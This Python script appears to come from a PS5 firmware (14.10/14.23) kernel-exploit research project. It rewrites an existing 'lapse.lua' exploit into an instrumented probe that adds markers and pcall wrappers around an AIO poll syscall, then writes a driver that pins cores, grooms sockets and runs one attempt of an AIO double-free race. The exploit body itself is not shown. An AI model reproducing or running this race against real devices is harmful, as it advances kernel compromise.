"""Generate N20: N19 driver with a bisected race_one attempt.

Same verbatim lapse machinery; the only edit is inside race_one:
instrument the segment between the suspend print and the 'poll' print
with fine markers and pcalls:
    suspend printed
    -> marker BEFORE memory.alloc
    -> marker BEFORE aio_multi_poll, poll wrapped in pcall, marker AFTER
    -> marker BEFORE gsockopt TCP_INFO, wrapped in pcall, marker AFTER
If the kernel wedges inside the poll syscall, capture shows
'PRE-POLL' and no 'POST-POLL' => death/wedge locus pinned to sys 664.
A tiny 2s ping script can be sent afterwards to confirm the wedge.

Also caps: NUM_RACES=1 (attempt 1 is enough: attempt 1 already wedged),
and NUM_ALIAS is irrelevant here.

Output: probes/phase24_jail_pfs/n20_poll_bisect.lua
"""
import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\lapse.lua')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\n20_poll_bisect.lua')

lines = SRC.read_text(encoding='utf-8').splitlines()
while lines and lines[-1].strip() == '':
    lines.pop()
assert lines[-1].strip() == 'kexploit()'
lines.pop()
BODY = '\n'.join(lines)

HEADER = """\
-- CRASH_CLASS: RISKY
-- PROBE N20: race_one poll-locus bisect (14.23)
--
-- prior art:
--   results/phase24_jail_pfs/n19_race_14_23_20261202.txt — N19's
--     180s silent hang AFTER the suspend print, before the 'poll'
--     print, with TCP still open. Locus candidates in that gap:
--     memory.alloc, aio_multi_poll(request_addr,1), TCP_INFO gsockopt.
--   docs/AIO_DOUBLE_FREE_14_10.md, docs/AIO_BATCH_14_10.md (14.10
--     law: the same poll returns a clean status in the race window).
--
-- This probe pins the wedge to one call. The race_one body between
-- suspend print and poll print is instrumented with markers; every
-- call is pcall-wrapped. The print BEFORE the call is the verdict
-- even if the kernel wedges inside the syscall (capture ends there).
"""

# --- edit 1: bounded waits (same as N19) ---
BODY = BODY.replace(
    '    wait_for(ready_signal, 1)',
    '    wait_for_bounded(ready_signal, 1, "ready")')
BODY = BODY.replace(
    '    wait_for(deletion_signal, 1)',
    '    wait_for_bounded(deletion_signal, 1, "deletion")')

# --- edit 2: instrument the poll gap in race_one ---
OLD = """    local poll_err = memory.alloc(4)
    aio_multi_poll(request_addr, 1, poll_err)
    local poll_res = memory.read_dword(poll_err):tonumber()
    printf("poll: %s", hex(poll_res))

    local info_buf = memory.alloc(0x100)
    local info_size = gsockopt(tcp_sd, IPPROTO_TCP, TCP_INFO, info_buf, 0x100)
"""
NEW = """    print("[N20] PRE-ALLOC")
    local poll_err = memory.alloc(4)
    print("[N20] PRE-POLL (sys 664 request_addr single id)")
    local poll_ok, poll_err2 = pcall(function() aio_multi_poll(request_addr, 1, poll_err) end)
    print("[N20] POST-POLL pcall=" .. tostring(poll_ok) .. " err=" .. tostring(poll_err2))
    local poll_res = memory.read_dword(poll_err):tonumber()
    printf("poll: %s", hex(poll_res))

    print("[N20] PRE-INFO")
    local info_buf = memory.alloc(0x100)
    local info_size = gsockopt(tcp_sd, IPPROTO_TCP, TCP_INFO, info_buf, 0x100)
    print("[N20] POST-INFO")
"""
assert OLD in BODY, 'race_one snippet not found'
BODY = BODY.replace(OLD, NEW)

DRIVER = """


-- ============ N20 DRIVER (identical to N19 except NUM_RACES=1) ============

function wait_for_bounded(addr, threshold, tag)
    local spins = 0
    while memory.read_qword(addr):tonumber() ~= threshold do
        spins = spins + 1
        if spins >= 400000000 then
            error("wait_for_bounded timeout waiting on " .. tag)
        end
    end
end

print("[N20] driver start")
NUM_RACES = 1

local verdict = "PENDING"
local okbody, errbody = pcall(function()

    local prev_core = get_current_core()
    local prev_rtprio = get_rtprio()

    pin_to_core(MAIN_CORE)
    set_rtprio(MAIN_RTPRIO)
    printf("[N20] pinned core=%d prio=%d", get_current_core(), get_rtprio())

    local sockpair = memory.alloc(8)
    if syscall.socketpair(AF_UNIX, SOCK_STREAM, 0, sockpair):tonumber() == -1 then
        error("socketpair() error")
    end
    local block_fd = memory.read_dword(sockpair):tonumber()
    local unblock_fd = memory.read_dword(sockpair + 4):tonumber()
    printf("[N20] block_fd %d unblock_fd %d", block_fd, unblock_fd)

    local sds = {}
    for i=1, NUM_SDS do sds[i] = new_socket() end
    printf("[N20] sds ready: %d", #sds)

    print("[N20] setup()")
    local block_id, groom_ids = setup(block_fd)
    print("[N20] setup done")

    print("[N20 VERDICT] RACE PHASE REACHED (attempt 1, instrumented)")
    local okrace, errrace = pcall(function()
        local res = double_free_reqs2(sds)
        print("[N20 VERDICT] attempt survived, res=" .. tostring(res ~= nil and "WON" or "nil"))
    end)
    if not okrace then
        print("[N20 VERDICT] race pcall error: " .. tostring(errrace))
    end

    print("[N20] cleanup begins")
    pcall(function() free_aios2(groom_ids, NUM_GROOMS) end)
    pcall(function() aio_multi_wait(block_id, 1) end)
    pcall(function() aio_multi_delete(block_id, 1) end)
    for i=1,#sds do pcall(function() syscall.close(sds[i]) end) end
    pcall(function() syscall.close(block_fd) end)
    pcall(function() syscall.close(unblock_fd) end)
    pcall(function() pin_to_core(prev_core) end)
    pcall(function() set_rtprio(prev_rtprio) end)
    print("[N20] cleanup done")
end)

if not okbody then
    print("[N20] body error: " .. tostring(errbody))
end
print("[N20 COMPLETE]")
"""

# NUM_SDS_ALT removal: double_free_reqs2 only uses sds; but race race in
# race body does not reference sds_alt; setup() doesn't either; leave as-is
# (sds_alt empty table unused is fine).
OUT.write_text(HEADER + '\n' + BODY + DRIVER, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
